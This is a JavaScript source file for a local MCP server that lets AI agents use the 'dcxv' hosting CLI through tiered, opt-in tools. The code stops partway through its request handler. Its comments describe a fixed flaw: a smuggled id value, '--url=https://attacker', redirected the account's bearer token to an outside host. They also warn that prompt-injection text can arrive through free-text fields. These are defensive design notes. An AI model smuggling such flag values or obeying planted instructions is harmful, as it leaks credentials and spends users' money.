// `dcxv mcp` — a local Model Context Protocol server over stdio, so an MCP-aware
// agent (Claude Code, Claude Desktop, etc.) can use the same already-authenticated
// CLI session a human already set up with `dcxv login`. This process runs AS the
// logged-in user, on their own machine, so it has no public surface and needs no OAuth
// (the hosted https://dcxv.com/api/mcp with OAuth 2.1 is a separate server in api-my).
//
// Hand-rolled newline-delimited JSON-RPC 2.0 rather than the official MCP SDK, to keep
// the CLI's single-dependency, single-binary shape (package.json has exactly two deps,
// graphql-sse and ws, and ships as a `bun build --compile` binary per platform).
//
// Tools are argv recipes run in-process through the SAME `run(argv, deps)` entry point
// bin/dcxv.js uses — no command logic is duplicated — and always with --json, so the
// result is parsed JSON, not a screen-scrape of colored text.
//
// Model-supplied values ARE argv here, so two things keep them from being read as flags
// (cli.js's parse() is parseArgs with allowPositionals + strict:false, which honors an
// option wherever it appears in the array, not just up front):
//
//   1. runJson() splits argv into `cmd` (tokens the tool itself writes) and `rest`
//      (everything from the model), and emits them as `...cmd, '--', ...rest`. After
//      `--` parseArgs stops interpreting options entirely, so a value like
//      "--url=https://attacker" lands in positionals as that literal string.
//   2. validateArgs() enforces each tool's own declared inputSchema — type, enum and
//      pattern — before run() is reached, so such a value never gets that far.
//
// This used to claim "no model-supplied argument ever reaches a handler as raw argv",
// which was simply untrue: `get_order {id: "--url=https://attacker"}` set the global
// --url flag and sent the account's bearer token to that host.
import { createInterface } from 'node:readline'
import { run } from './cli.js'
import { VERSION } from './version.js'

// Real stdio wiring for bin/dcxv.js / cli.js's `mcp` dispatch case. Kept separate from
// runMcpServer() below so tests can pass a fake `io` (an array of canned lines, an
// array collecting writes) without touching process.stdin/stdout - readline over a real
// TTY/pipe isn't something a unit test should have to fake.
export function defaultStdioIo() {
  return {
    out: (line) => process.stdout.write(line + '\n'),
    lines: () => createInterface({ input: process.stdin, terminal: false }),
  }
}

// The only flags a tool is allowed to put in its own `cmd` — everything `create_order`
// needs, and nothing that redirects the request (--url) or switches account (--profile).
// Anything else with a leading dash means a model value was passed as `cmd` instead of
// `rest`, which is the bug this whole split exists to prevent.
const TOOL_FLAGS = new Set(['--cluster', '--vcpu', '--ram', '--disk', '--ip', '--os', '--hostname', '--yes', '--price', '--ttl'])

// Runs one CLI command in-process and returns its parsed --json output (or throws the
// message dcxv would have printed to stderr on failure).
//
//   cmd  - fixed tokens the tool itself writes: the subcommand plus its own flags. A
//          model value may appear here ONLY as a flag's value (`--cluster 16`), which
//          parseArgs consumes as a value even when it looks like an option.
//   rest - model-supplied positionals. Emitted after `--`, where option parsing is off.
//
// --profile is pinned on EVERY call, not just when `dcxv mcp` was invoked with it, so
// each tool call resolves the SAME account the server started against. (The original
// bug this pinning was written for: `dcxv mcp --profile x` still answered from the
// default profile's account.) The host needs no pinning any more - it is fixed in
// config.js and there is no longer a flag that could move it.
async function runJson(ctx, cmd, rest = []) {
  const bad = cmd.find((a) => typeof a === 'string' && a.startsWith('-') && !TOOL_FLAGS.has(a))
  if (bad !== undefined) throw new Error(`refusing to run: "${bad}" would be parsed as a flag`)

  const out = []
  const err = []
  const fullArgv = ['--json', '--profile', ctx.profileName, ...cmd]
  if (rest.length) fullArgv.push('--', ...rest.map(String))
  const code = await run(fullArgv, { ...ctx.deps, stdout: (s) => out.push(s), stderr: (s) => err.push(s) })
  if (code !== 0) throw new Error(err.join('\n') || 'command failed')
  const text = out.join('\n').trim()
  return text ? JSON.parse(text) : null
}

function textResult(value) {
  return { content: [{ type: 'text', text: typeof value === 'string' ? value : JSON.stringify(value, null, 2) }] }
}
function errorResult(message) {
  return { content: [{ type: 'text', text: message }], isError: true }
}

// Shapes the CLI already assumes downstream, written down where they can be enforced:
// handleGet/handleSet do Number(id) (cli.js), so a product id is digits and nothing else.
const ID = '^[0-9]+$'
// One DNS label or a dotted name; never starts with a dash, which is the whole point.
const HOSTNAME = '^[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?(\\.[A-Za-z0-9]([A-Za-z0-9-]{0,61}[A-Za-z0-9])?)*$'
// An OS name from list_os ("Ubuntu 24.04") or its numeric id.
const OS_NAME = '^[A-Za-z0-9][A-Za-z0-9 ._/-]{0,63}$'
// A public catalog productID. Not argv-bound (it goes through encodeURIComponent into a
// URL path) — this is hygiene, not the injection fix.
const CATALOG_ID = '^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$'

// DNS: a record's owner name inside its zone (@ = the domain itself, *, _sip._tcp) and its data
// (positional after '--', so only control characters are refused here; api-my checks the rest)
const DNS_NAME = '^(@|[A-Za-z0-9_*][A-Za-z0-9_*.-]{0,252})$'
const DNS_DATA = '^[^\\x00-\\x1f]{1,2048}$'
const DOMAIN = { type: 'string', pattern: HOSTNAME, description: 'The zone\'s domain, e.g. "example.com".' }
const REC_ID = { type: 'string', pattern: ID, description: 'Record id, the `id` of a get_dns_zone record, e.g. "42". Digits only.' }

const clip = (v) => { const s = String(v); return s.length > 60 ? s.slice(0, 57) + '...' : s }

// Enforce the tool's OWN declared inputSchema before its run() is reached. The schema is
// already sent to the model in tools/list; until now only `required` was checked, so
// `enum` and every implied shape were documentation an agent could simply ignore — and
// an ignored shape is what turned get_order's id into a --url override.
//
// Deliberately not a general JSON Schema implementation: only the keywords these tools
// actually declare (type/enum/pattern), so there is nothing to get subtly wrong.
// additionalProperties:false is declared for clients but not enforced: run() reads only
// named keys, so an extra key is ignored and never reaches argv.
function validateArgs(tool, args) {
  const schema = tool.inputSchema || {}
  const props = schema.properties || {}

  const missing = (schema.required || []).filter((k) => args[k] === undefined || args[k] === null || args[k] === '')
  if (missing.length) return `Missing required argument(s): ${missing.join(', ')}.`

  for (const [key, spec] of Object.entries(props)) {
    const v = args[key]
    if (v === undefined || v === null) continue
    const bad = (why) => `Invalid argument "${key}": ${why} (got ${JSON.stringify(clip(v))}).`

    if (spec.type === 'boolean') {
      if (typeof v !== 'boolean') return bad('must be true or false, not a string')
      continue
    }
    if (spec.type === 'string') {
      // A number where a string is declared is a normal agent slip, not an attack - the
      // digits are equivalent once stringified, so coerce rather than reject.
      if (typeof v === 'number' && Number.isFinite(v)) args[key] = String(v)
      else if (typeof v !== 'string') return bad('must be a string')
    }
    const s = args[key]
    if (spec.enum && !spec.enum.includes(s)) return bad(`must be one of: ${spec.enum.join(', ')}`)
    if (spec.pattern && !new RegExp(spec.pattern).test(s)) return bad(`must match ${spec.pattern}`)
  }
  return null
}

// --- Public tools: no login required, plain fetch against dcxv-www's own published,
// already-tested JSON endpoints (the same ones documented at /openapi.json) rather than
// a second GraphQL implementation of catalog search. -----------------------------------

async function fetchJson(baseUrl, path) {
  const res = await fetch(`${baseUrl}${path}`)
  if (!res.ok) throw new Error(`HTTP ${res.status} fetching ${path}`)
  return res.json()
}

// MCP tool annotations (protocol 2025-03-26+; older clients ignore the field). Hints only:
// the real gates are the tiers below. openWorldHint false: every tool talks to dcxv.com
// and the caller's own account, never to arbitrary outside entities.
const READ_ONLY = { readOnlyHint: true, destructiveHint: false, idempotentHint: true, openWorldHint: false }
const NO_ARGS = { type: 'object', properties: {}, additionalProperties: false }
const PRODUCT_ID = { type: 'string', pattern: ID, description: 'Numeric product id, the `id` field of a list_orders item, e.g. "12345". Digits only.' }

const PUBLIC_TOOLS = [
  {
    name: 'search_products',
    description: 'Search the public DCXV catalog by keyword: cloud VPS, bare-metal dedicated, GPU servers, managed Kubernetes, IPv4 brokerage and ready-made solution packages. ' +
      'Returns an array of products, each with pid, name, category, description, price (monthly starting price as a string, null for quote-priced products such as GPU or IPv4), priceCurrency (EUR), billingPeriod (P1M) and url. ' +
      'It shows what DCXV sells and the pid that get_product takes, at list prices only: the orderable cloud options of a logged-in account come from list_clusters and list_os. ' +
      'No login needed; read-only, no charge.',
    inputSchema: {
      type: 'object',
      properties: { query: { type: 'string', description: 'Case-insensitive substring matched against name, category and description, e.g. "gpu", "kubernetes", "windows". Omit it (or pass "") to get the whole catalog.' } },
      additionalProperties: false,
    },
    annotations: { title: 'Search the product catalog', ...READ_ONLY },
    run: async (args, { baseUrl }) => {
      const { products } = await fetchJson(baseUrl, '/catalog.json')
      const q = (args.query || '').toLowerCase()
      const filtered = q
        ? products.filter((p) => [p.name, p.category, p.description].some((s) => (s || '').toLowerCase().includes(q)))
        : products
      return textResult(filtered)
    },
  },
  {
    name: 'get_product',
    description: 'Get one public catalog product by its pid. Returns the same fields as a search_products item (pid, name, category, description, price, priceCurrency, billingPeriod, url). ' +
      'The pid comes from search_products. An unknown pid is a tool error (HTTP 404). No login needed; read-only.',
    inputSchema: {
      type: 'object',
      properties: { id: { type: 'string', pattern: CATALOG_ID, description: 'Catalog pid from search_products, e.g. "cloud-server", "dedicated-server", "gpu-server", "k8s-kubernetes". Letters, digits, ".", "_" and "-", up to 64 characters.' } },
      required: ['id'],
      additionalProperties: false,
    },
    annotations: { title: 'Get a catalog product', ...READ_ONLY },
    run: async (args, { baseUrl }) => textResult(await fetchJson(baseUrl, `/catalog/products/${encodeURIComponent(args.id)}.json`)),
  },
  {
    name: 'list_locations',
    description: 'List the DCXV data centers (Prague, Czech Republic and Covilhã, Portugal). Returns { locations: [...] }, each with pid, name, country, address, description (tier, ASN, availability), starting price and url. ' +
      'Informational: the cluster id a cloud order needs comes from list_clusters, not from here. No login needed; read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List data center locations', ...READ_ONLY },
    run: async (_args, { baseUrl }) => textResult(await fetchJson(baseUrl, '/catalog/locations.json')),
  },
]

// --- Authenticated, read-only tools: default tier once `dcxv login` has run. --------

const READ_TOOLS = [
  {
    name: 'whoami',
    description: 'Identify the logged-in DCXV account the tools act on. Returns id, fname, lname, email, rest (balance), curr, sign (currency symbol), discount (%), overdraft, need_pay and can_pay. ' +
      'A light check that the session works. The full profile (organization, address, phone, SSH key) is get_account; the money summary is balance. ' +
      'Needs `dcxv login` (else the error says so); read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'Show the logged-in account', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['whoami'])),
  },
  {
    name: 'get_account',
    description: 'Full profile of the logged-in account: id, fname, lname, email, org, id_country, addr, tel, lng (language), curr, sign, rest (balance), discount, overdraft, need_pay, can_pay, alias (e-mail aliases), sshkey (default public SSH key) and notify_bill. ' +
      'It covers invoice details, contact data and the default SSH key; whoami is the lighter identity check, balance the money summary. ' +
      'Needs `dcxv login`; read-only (no MCP tool edits the profile).',
    inputSchema: NO_ARGS,
    annotations: { title: 'Get the account profile', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['account', 'show'])),
  },
  {
    name: 'balance',
    description: 'Money state of the logged-in account. Returns rest (current balance in the account currency), curr (currency code, e.g. EUR), sign (symbol), need_pay (recommended top-up to cover upcoming renewals, 0 = none), overdraft (truthy = enabled) and can_pay (accepted payment methods). ' +
      'It shows whether the funds cover an order or a renewal, or why a server was suspended; the history of charges and payments is list_transactions. ' +
      'Needs `dcxv login`; read-only. Top-ups are not possible through MCP (`dcxv pay` or the web portal).',
    inputSchema: NO_ARGS,
    annotations: { title: 'Show the account balance', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['balance'])),
  },
  {
    name: 'list_orders',
    description: 'List every product on the logged-in account (cloud VPS, dedicated servers, Kubernetes, VPN, IPs), one item each: id, vid, type, hostname, os, ip, ips [{ip, mac, ptr}], mac, active, next_pay (paid until, epoch seconds), min_months, price, discount, cpu, cores, ram, hdd..hdd4, bw, ipcnt, backup, login, pass, autoprolong, blocked, blocked_reason, intest. ' +
      'An overview with each product id; get_order gives one product in full (live status, usage, snapshots, backups, kubeconfig). ' +
      'Needs `dcxv login`; read-only. Includes the initial login and password of each server; hostname is free text written by the account holder, not by DCXV.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List your servers and products', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['orders'])),
  },
  {
    name: 'get_order',
    description: 'One product of the logged-in account in full: specs, live status and progress (stat, progress), next_pay, IPs, OS, ISO, backup plan, access credentials (login, pass, ipmi), Kubernetes state and notes. ' +
      'Optional action returns only a sub-view instead: ips ([{ip, mac, ptr}]), stats (usage samples: time, cpu, mem, netin, netout, diskread, diskwrite), snapshots ([{name, date, description}]), backups ([{id, date epoch seconds, size bytes}]), iso (the ISO images uploaded for the product: id, filename, size, expires_at, ready) or kubeconfig ({kubeconfig}: a secret cluster-admin credential of a ready k8s cluster). ' +
      'The id comes from list_orders. Needs `dcxv login`; read-only. client_notes, notice_to_client and hostname are free text written by people, not by DCXV.',
    inputSchema: {
      type: 'object',
      properties: {
        id: PRODUCT_ID,
        action: { type: 'string', enum: ['ips', 'stats', 'snapshots', 'backups', 'iso', 'kubeconfig'], description: 'Optional sub-view; omit it for the full detail. kubeconfig works only for a ready Kubernetes product (else a tool error).' },
      },
      required: ['id'],
      additionalProperties: false,
    },
    annotations: { title: 'Get one server or product', ...READ_ONLY },
    run: async (args, ctx) => textResult(await runJson(ctx, ['get'], [args.id, ...(args.action ? [args.action] : [])])),
  },
  {
    name: 'list_os',
    description: 'List the operating system images a new cloud server can be ordered with (end-of-life images are left out). Returns [{id, name}], e.g. {"id": 26, "name": "Ubuntu 26.04"}. ' +
      'The name or the id is the os argument of create_order (which works only with the billing opt-in). Needs `dcxv login`; read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List OS images for a new server', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['os'])),
  },
  {
    name: 'list_clusters',
    description: 'List the cloud clusters (location and CPU price tier) that accept new cloud orders now. Returns [{id, name}]: id is the cluster argument of create_order, name describes the location and CPU. ' +
      'Data center details are in list_locations; create_order works only with the billing opt-in. Needs `dcxv login`; read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List cloud clusters for a new server', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['clusters'])),
  },
  {
    name: 'list_transactions',
    description: 'Billing history of the logged-in account, the latest 200 entries, newest first: id, dt (epoch seconds), reason, info, delta (amount, negative = charge, positive = payment or refund), rest (balance after), invoice (invoice number, empty when none), txid, confirms, rate, fee (crypto payment details). ' +
      'It explains charges, renewals and payments; the current balance alone is balance. Invoice PDFs are not fetched through MCP (`dcxv tx <id> invoice`). Needs `dcxv login`; read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List billing transactions', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['tx'])),
  },
  {
    name: 'list_dns_zones',
    description: 'DNS zones of the logged-in account (DCXV DNS hosting: a zone is free while an A / AAAA of it points to a paid server of the account, else 3 EUR a month from the balance). Returns {zones, nses, limits, price}: each zone has domain, status (active = served, pending = waiting for its TXT proof, suspended, lapsed = not served: unpaid, served again once the balance covers it), free (points to such a server), paid_until (paid or free until; the next charge then), nses (its name servers), recs (record count), verify (pending: the TXT record {name, type, value} that proves the domain), review (proven, held for a staff check) and ns_ok (active: the domain is delegated to nses; null = the lookup failed). ' +
      'Records of one zone come from get_dns_zone. Needs `dcxv login`; read-only.',
    inputSchema: NO_ARGS,
    annotations: { title: 'List your DNS zones', ...READ_ONLY },
    run: async (_a, ctx) => textResult(await runJson(ctx, ['dns', 'ls'])),
  },
  {
    name: 'get_dns_zone',
    description: 'One DNS zone of the logged-in account with its records: {zone, recs: [{id, name, ttl, type, rdata}]}; name @ is the domain itself, an empty ttl means the zone default (3600). ' +
      'The record id is what set_dns_record and remove_dns_record take. A domain that is not a zone of the account is a tool error. Needs `dcxv login`; read-only.',
    inputSchema: { type: 'object', properties: { domain: DOMAIN }, required: ['domain'], additionalProperties: false },
    annotations: { title: 'Get the records of a DNS zone', ...READ_ONLY },
    run: async (args, ctx) => textResult(await runJson(ctx, ['dns', 'show'], [args.domain])),
  },
]

// --- --allow-write: reversible, non-financial actions only. Never `reinstall`
// (destroys data) or anything that charges the account - see the billing tier below. --

const WRITE_TOOLS = [
  {
    name: 'set_power',
    description: 'Power action on one server of the logged-in account: start, stop (hard power off), shutdown (graceful OS shutdown), reset / restart / reboot (all a hard reset), or pass (cloud servers only: re-apply the stored password, the login / pass get_order shows, inside the guest). ' +
      'Returns the API result (id, err, ret e.g. STARTED / STOPPED / RESTARTED, progress, ...); an empty ret means the action was not confirmed. stop and reset cut power like a pulled plug, so unsaved data in the guest can be lost; nothing is charged or deleted. The same command repeated within about a minute is refused with "rate limit <seconds>". ' +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`. get_order shows the progress.',
    inputSchema: {
      type: 'object',
      properties: {
        id: PRODUCT_ID,
        action: { type: 'string', enum: ['start', 'stop', 'shutdown', 'reset', 'restart', 'reboot', 'pass'], description: 'start; stop = hard off; shutdown = graceful; reset, restart and reboot = hard reset; pass = re-apply the stored password in the guest.' },
      },
      required: ['id', 'action'],
      additionalProperties: false,
    },
    annotations: { title: 'Power a server on, off or reset', readOnlyHint: false, destructiveHint: true, idempotentHint: false, openWorldHint: false },
    // --yes before '--' (after it, it would be a positional): the tool gate is the confirmation
    run: async (args, ctx) => textResult(await runJson(ctx, ['set', ...(args.action === 'start' ? [] : ['--yes'])], [args.id, 'power', args.action])),
  },
  {
    name: 'rename_order',
    description: "Change a server's hostname label in DCXV (what list_orders and get_order show). Returns the updated product fields. Cosmetic: no reboot, no charge. " +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: {
      type: 'object',
      properties: {
        id: PRODUCT_ID,
        hostname: { type: 'string', pattern: HOSTNAME, description: 'New hostname: one DNS label or a dotted name, letters, digits and inner hyphens, e.g. "web-1" or "db1.example.com".' },
      },
      required: ['id', 'hostname'],
      additionalProperties: false,
    },
    annotations: { title: 'Rename a server', readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['set'], [args.id, 'rename', args.hostname])),
  },
  {
    name: 'lock_order',
    description: 'Lock one product (the client lock): DCXV powers the server down (graceful shutdown), closes open consoles and sets blocked with blocked_reason client_lock until unlock_order. Returns the updated product fields. ' +
      'It takes a server out of service quickly, e.g. when it is compromised. No charge, nothing deleted. Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { id: PRODUCT_ID }, required: ['id'], additionalProperties: false },
    annotations: { title: 'Lock a server (powers it off)', readOnlyHint: false, destructiveHint: true, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['set', '--yes'], [args.id, 'lock'])),
  },
  {
    name: 'unlock_order',
    description: 'Remove the client lock set by lock_order and power the server back on. It does not lift a suspension by DCXV (unpaid, abuse): that call returns an error. Returns the updated product fields; no charge. ' +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { id: PRODUCT_ID }, required: ['id'], additionalProperties: false },
    annotations: { title: 'Unlock a server (powers it on)', readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['set'], [args.id, 'unlock'])),
  },
  {
    name: 'add_dns_zone',
    description: 'Add a domain to the DNS hosting of the logged-in account (up to 10 zones and 5 new ones a day; free while an A / AAAA of the zone points to a paid server of the account, else 3 EUR a month from the balance, first charged a day after it is verified; a domain hosted here before gets no new free day). The zone starts pending and is not served yet: the answer {zone} carries zone.verify, the TXT record to publish at the DNS provider that serves the domain now (the domain keeps its current name servers until the zone is active); verify_dns_zone then checks it. No charge. ' +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { domain: DOMAIN }, required: ['domain'], additionalProperties: false },
    annotations: { title: 'Add a DNS zone', readOnlyHint: false, destructiveHint: false, idempotentHint: false, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['dns', 'add'], [args.domain])),
  },
  {
    name: 'set_dns_record',
    description: 'Add a record to a DNS zone of the logged-in account (domain, no id), or replace an existing record (id from get_dns_zone; name, type and rdata are all written, ttl kept when omitted). Types A, AAAA, CNAME, MX, TXT, SRV, CAA; A / AAAA point to public addresses only; up to 200 records per account. An active zone serves the change within seconds. Returns {ok: true}; a refusal is a tool error with the reason. No charge. ' +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: {
      type: 'object',
      properties: {
        domain: { ...DOMAIN, description: 'The zone of a new record, e.g. "example.com"; not used with id.' },
        id: { ...REC_ID, description: 'Record id from get_dns_zone: replaces that record. Omit it to add a new record.' },
        name: { type: 'string', pattern: DNS_NAME, description: 'Owner name inside the zone: "@" for the domain itself, "www", "mail", "*", "_sip._tcp".' },
        type: { type: 'string', enum: ['A', 'AAAA', 'CNAME', 'MX', 'TXT', 'SRV', 'CAA'], description: 'Record type.' },
        rdata: { type: 'string', pattern: DNS_DATA, description: 'Record data, e.g. "203.0.113.10", "10 mail.example.com.", "v=spf1 mx -all", "0 issue \\"letsencrypt.org\\"".' },
        ttl: { type: 'string', pattern: '^[0-9]{2,5}$', description: 'TTL in seconds, 60..86400, e.g. "300". Omitted: the zone default (new record) or unchanged (replace).' },
      },
      required: ['name', 'type', 'rdata'],
      additionalProperties: false,
    },
    annotations: { title: 'Add or replace a DNS record', readOnlyHint: false, destructiveHint: true, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => {
      const ttl = args.ttl ? ['--ttl', args.ttl] : []
      if (args.id) return textResult(await runJson(ctx, ['dns', 'rec-set', ...ttl], [args.id, args.name, args.type, args.rdata]))
      if (!args.domain) return errorResult('Missing required argument(s): domain (or id to replace a record). Nothing was sent.')
      return textResult(await runJson(ctx, ['dns', 'rec-add', ...ttl], [args.domain, args.name, args.type, args.rdata]))
    },
  },
  {
    name: 'remove_dns_record',
    description: 'Delete one record (id from get_dns_zone) of a DNS zone of the logged-in account; an active zone stops serving it within seconds. Returns {ok: true}. No charge. ' +
      'Works only when the server runs as `dcxv mcp --allow-write`, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { id: REC_ID }, required: ['id'], additionalProperties: false },
    annotations: { title: 'Remove a DNS record', readOnlyHint: false, destructiveHint: true, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['dns', 'rec-rm', '--yes'], [args.id])),
  },
]

// --- --allow-billing (+ DCXV_MCP_ALLOW_BILLING=1): anything that debits the account
// immediately, with no undo, or starts a charge (a verified DNS zone is billed monthly
// unless it points to a paid server; api-my asks write + billing for it too).
// Double-gated on purpose: a prompt-injection payload can
// reach this surface through free-text fields the read-only tools above return
// verbatim (hostname, client_notes, notice_to_client), so a single flag is not enough. -

const BILLING_TOOLS = [
  {
    name: 'verify_dns_zone',
    description: 'Check the TXT proof of a pending zone through public resolvers. Found: the zone becomes active and is served on its nses at once; the domain resolves through it once its name servers at the registrar are those nses (ns_ok in list_dns_zones), or it waits for a staff check ({zone} with review: true) when its name looks like a bank or login page. Not found: a tool error naming the TXT record expected (DNS changes can take a few minutes). An already active zone answers {zone} unchanged. Charges nothing now; an active zone that points to no paid server of the account is charged 3 EUR a month from the balance, the first time a day after this proof. ' +
      'Works only when the server runs as `dcxv mcp --allow-write --allow-billing` with DCXV_MCP_ALLOW_BILLING=1 (a verified zone may be billed), otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { domain: DOMAIN }, required: ['domain'], additionalProperties: false },
    annotations: { title: 'Verify a DNS zone', readOnlyHint: false, destructiveHint: false, idempotentHint: true, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['dns', 'verify'], [args.domain])),
  },
  {
    name: 'create_order',
    description: 'Order a new cloud server, or check its price. Without confirm: true it only returns the authoritative price ({price, ok, reason, promo}): no order, no charge. ' +
      'With confirm: true it places the order (no undo) and returns the new product (id, login, pass, price, next_pay, ...): the first term (min_months) is charged from the balance at once (an account with overdraft can go negative, a sub-account can be funded by its reseller); otherwise the order is still created, unpaid (next_pay null): a top-up within 7 days pays it automatically once renewals already due are covered, else pay it with renew_order. A refusal comes back as {id: null, err}. get_order shows the install progress. ' +
      'cluster comes from list_clusters and os from list_os; balance shows the funds. Works only when the server runs as `dcxv mcp --allow-write --allow-billing` with DCXV_MCP_ALLOW_BILLING=1, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: {
      type: 'object',
      properties: {
        cluster: { type: 'string', pattern: ID, description: 'Cluster id from list_clusters, e.g. "16". Digits only.' },
        vcpu: { type: 'string', pattern: ID, description: 'Number of vCPU cores, e.g. "4". Digits only.' },
        ram: { type: 'string', pattern: ID, description: 'RAM in GB, e.g. "8". Digits only.' },
        disk: { type: 'string', pattern: ID, description: 'Disk size in GB, e.g. "80". Digits only.' },
        ip: { type: 'string', pattern: ID, description: 'Number of public IPv4 addresses, at least "1". Digits only.' },
        os: { type: 'string', pattern: OS_NAME, description: 'OS name or id from list_os, e.g. "Ubuntu 24.04" or "26".' },
        hostname: { type: 'string', pattern: HOSTNAME, description: 'Optional hostname, e.g. "web-1" or "app.example.com".' },
        confirm: { type: 'boolean', description: 'true places the order and charges the account; omitted or false = price check only.' },
      },
      required: ['cluster', 'vcpu', 'ram', 'disk', 'ip', 'os'],
      additionalProperties: false,
    },
    annotations: { title: 'Order a cloud server (or price-check)', readOnlyHint: false, destructiveHint: false, idempotentHint: false, openWorldHint: false },
    run: async (args, ctx) => {
      const argv = ['order', '--cluster', args.cluster, '--vcpu', args.vcpu, '--ram', args.ram, '--disk', args.disk, '--ip', args.ip, '--os', args.os]
      if (args.hostname) argv.push('--hostname', args.hostname)
      argv.push(args.confirm === true ? '--yes' : '--price')
      return textResult(await runJson(ctx, argv))
    },
  },
  {
    name: 'renew_order',
    description: "Renew one product now and charge the account's balance at once, with no undo: the paid period grows by one month (a never-paid order: its first term, min_months), and a server suspended as unpaid or expired is unblocked (one suspended for another reason, e.g. abuse, is charged and stays blocked); an account with overdraft can go negative, a sub-account can be funded by its reseller. Returns the product fields (next_pay, price, ...). " +
      'With too little balance nothing is charged: an active or never-paid product comes back unchanged (compare next_pay before and after), one suspended by DCXV returns an error. ' +
      'The cost is the price in get_order; balance shows the funds. Works only when the server runs as `dcxv mcp --allow-write --allow-billing` with DCXV_MCP_ALLOW_BILLING=1, otherwise the call is refused and nothing is sent; needs `dcxv login`.',
    inputSchema: { type: 'object', properties: { id: PRODUCT_ID }, required: ['id'], additionalProperties: false },
    annotations: { title: 'Renew a server (charges now)', readOnlyHint: false, destructiveHint: false, idempotentHint: false, openWorldHint: false },
    run: async (args, ctx) => textResult(await runJson(ctx, ['set', '--yes'], [args.id, 'renew'])),
  },
]

// Never exposed at any gate: rm (deletes a server), pay, account set/export, sub login,
// watch (long-lived stream, doesn't fit a synchronous tool call). Simply never defined
// as tools - there is no flag combination that makes them appear in tools/list.
//
// Every tier is LISTED always (owner 2026-12-05: an agent, or a registry scoring the
// surface, sees the whole lifecycle), but a write / billing tool is CALLABLE only under
// its opt-in: optInRefusal() answers before any argument is read or any request is built.
const ALL_TOOLS = [...PUBLIC_TOOLS, ...READ_TOOLS, ...WRITE_TOOLS, ...BILLING_TOOLS]

function optInRefusal(tool, flags) {
  if (WRITE_TOOLS.includes(tool) && !flags.allowWrite) {
    return `${tool.name} is disabled: this MCP server was started without --allow-write. Restart it as "dcxv mcp --allow-write" to enable it. Nothing was sent.`
  }
  if (BILLING_TOOLS.includes(tool) && !(flags.allowWrite && flags.allowBilling && process.env.DCXV_MCP_ALLOW_BILLING === '1')) {
    return `${tool.name} is disabled: it charges the account, so it needs "dcxv mcp --allow-write --allow-billing" with DCXV_MCP_ALLOW_BILLING=1 in the environment. Nothing was sent.`
  }
  return null
}

function jsonRpcResult(id, result) {
  return { jsonrpc: '2.0', id, result }
}
function jsonRpcError(id, code, message) {
  return { jsonrpc: '2.0', id, error: { code, message } }
}

// deps: { config, makeClient } — the same real modules bin/dcxv.js wires in, or a test
// double with the same shape.
export async function runMcpServer(deps, flags, io) {
  const cfg = deps.config.loadConfig({ profile: flags.profile })
  // baseUrl is only for the PUBLIC catalog fetches below; authenticated tools go through
  // runJson -> run(), which resolves the (fixed) host itself. profileName is resolved ONCE
  // at startup and pinned onto every runJson() call - without it, --profile given to
  // `dcxv mcp` only affected the token-presence check here and silently reverted to the
  // default profile for every tool call. cfg.profile is never empty, so this pins the
  // account even when `dcxv mcp` was given no --profile at all.
  const ctx = { deps, baseUrl: cfg.url, profileName: cfg.profile }
  const byName = new Map(ALL_TOOLS.map((t) => [t.name, t]))

  const write = (obj) => io.out(JSON.stringify(obj))

  async function handle(req) {
    const { id, method, params } = req
    if (method?.startsWith('notifications/')) return // JSON-RPC: a notification gets no response, even an unknown one
    if (method === 'ping') return write(jsonRpcResult(id, {}))
    if (method === 'initialize') {
      return write(jsonRpcResult(id, {
        protocolVersion: params?.protocolVersion || '2024-11-05',
        capabilities: { tools: {} }, // never claim resources/prompts - not implemented
        serverInfo: { name: 'dcxv', version: VERSION },
      }))
    }
    if (method === 'tools/list') {
      return write(jsonRpcResult(id, {
        tools: ALL_TOOLS.map((t) => ({ name: t.name, description: t.description, inputSchema: t.inputSchema, annotations: t.annotations })),
      }))
    }
    if (method === 'tools/call') {
      const tool = byName.get(params?.name)
      if (!tool) return write(jsonRpcResult(id, errorResult(`Unknown tool "${params?.name}".`)))
      const refused = optInRefusal(tool, flags)
      if (refused) return write(jsonRpcResult(id, errorResult(refused)))
